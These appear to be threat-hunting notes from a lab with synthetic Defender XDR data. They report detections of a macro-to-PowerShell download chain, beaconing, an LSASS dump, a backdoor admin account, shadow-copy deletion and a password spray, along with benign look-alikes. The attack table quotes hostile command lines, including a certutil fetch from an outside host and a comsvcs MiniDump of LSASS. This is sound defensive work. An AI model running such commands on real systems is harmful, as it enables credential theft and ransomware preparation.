# Investigation notes: what the hunts found in the lab data

Synthetic data, 3–4 Dec 2026, 12 hosts, Defender XDR style tables (`DeviceProcessEvents`, `DeviceNetworkEvents`, `DeviceLogonEvents`). Every row has a `Label` (benign/attack) used only by the tests, never by the hunts.

## WS-FIN-07 (user CORP\a.weber): 6 of 8 hunts
| Time (UTC) | Hunt | What happened | ATT&CK |
|---|---|---|---|
| 09:14:06 | H01 | `WINWORD.EXE` → `powershell.exe -nop -w hidden -enc ...`, decodes to a `Net.WebClient` download of `u.exe` from 198.51.100.200 | T1566.001, T1059.001 |
| 09:16:06 | H02 | `certutil -urlcache -split -f http://198.51.100.200/tools.zip` | T1105 |
| 09:20 → end | H07 | `u.exe` → 198.51.100.200:443, 466 connections, average interval ~299 s over 39 hours | T1071.001 |
| 09:22:06 | H03 | `rundll32 comsvcs.dll, MiniDump 664` (LSASS PID) to `C:\Users\Public\l.dmp` | T1003.001 |
| 09:24–09:25 | H04 | `net user svc_backup2 /add`, then `net localgroup administrators svc_backup2 /add` | T1136.001, T1098 |
| 09:40:06 | H05 | `vssadmin delete shadows /all /quiet` | T1490 |

H08 (rare parent-child pairs) also surfaces `winword→powershell`, `powershell→u.exe` and `u.exe→rundll32/net/vssadmin`, alongside 3 harmless admin one-offs. That's what stack counting looks like in practice: a short list for a human to read, not a verdict.

**Reading:** a macro launched a download cradle, the dropped implant beaconed every ~5 minutes, then it dumped credentials, created a backdoor admin and deleted recovery points. That's a ransomware-precursor chain. Isolate the host, reset a.weber and any credentials cached on WS-FIN-07, disable `svc_backup2`, and block 198.51.100.200.

## DC-01: H06 password spray
203.0.113.45 failed against 15 different accounts within about 100 seconds on 4 Dec 02:10 UTC, with one attempt per account. A per-account brute-force threshold would never fire. No successful logon from that IP follows in the data.

## What the look-alikes taught me
| Looks like | Actually | Why the hunt ignores it |
|---|---|---|
| Encoded PowerShell from `CcmExec.exe` | SCCM running `Get-HotFix` | H01 requires an Office parent |
| `certutil -hashfile` | Admin checking a package hash | H02 needs `urlcache`/`verifyctl` plus a URL |
| `net localgroup "Remote Desktop Users" ... /add` | Help-desk change | H04 needs the Administrators group |
| `vssadmin list shadows` | Backup agent | H05 needs `delete` |
| `MsMpEng.exe` → same IP every hour | Defender updates | H07 needs an average interval ≤ 15 min |

## Limits
- The interpreter covers a subset of KQL (see kql-subset.md). The queries use standard Advanced Hunting column names, but running them in a real Defender or Sentinel tenant is the next validation step.
- Thresholds (10 accounts / 30 min, 50 connections / 6 h / 15 min) are tuned for this lab. In production they would be tuned against a baseline.
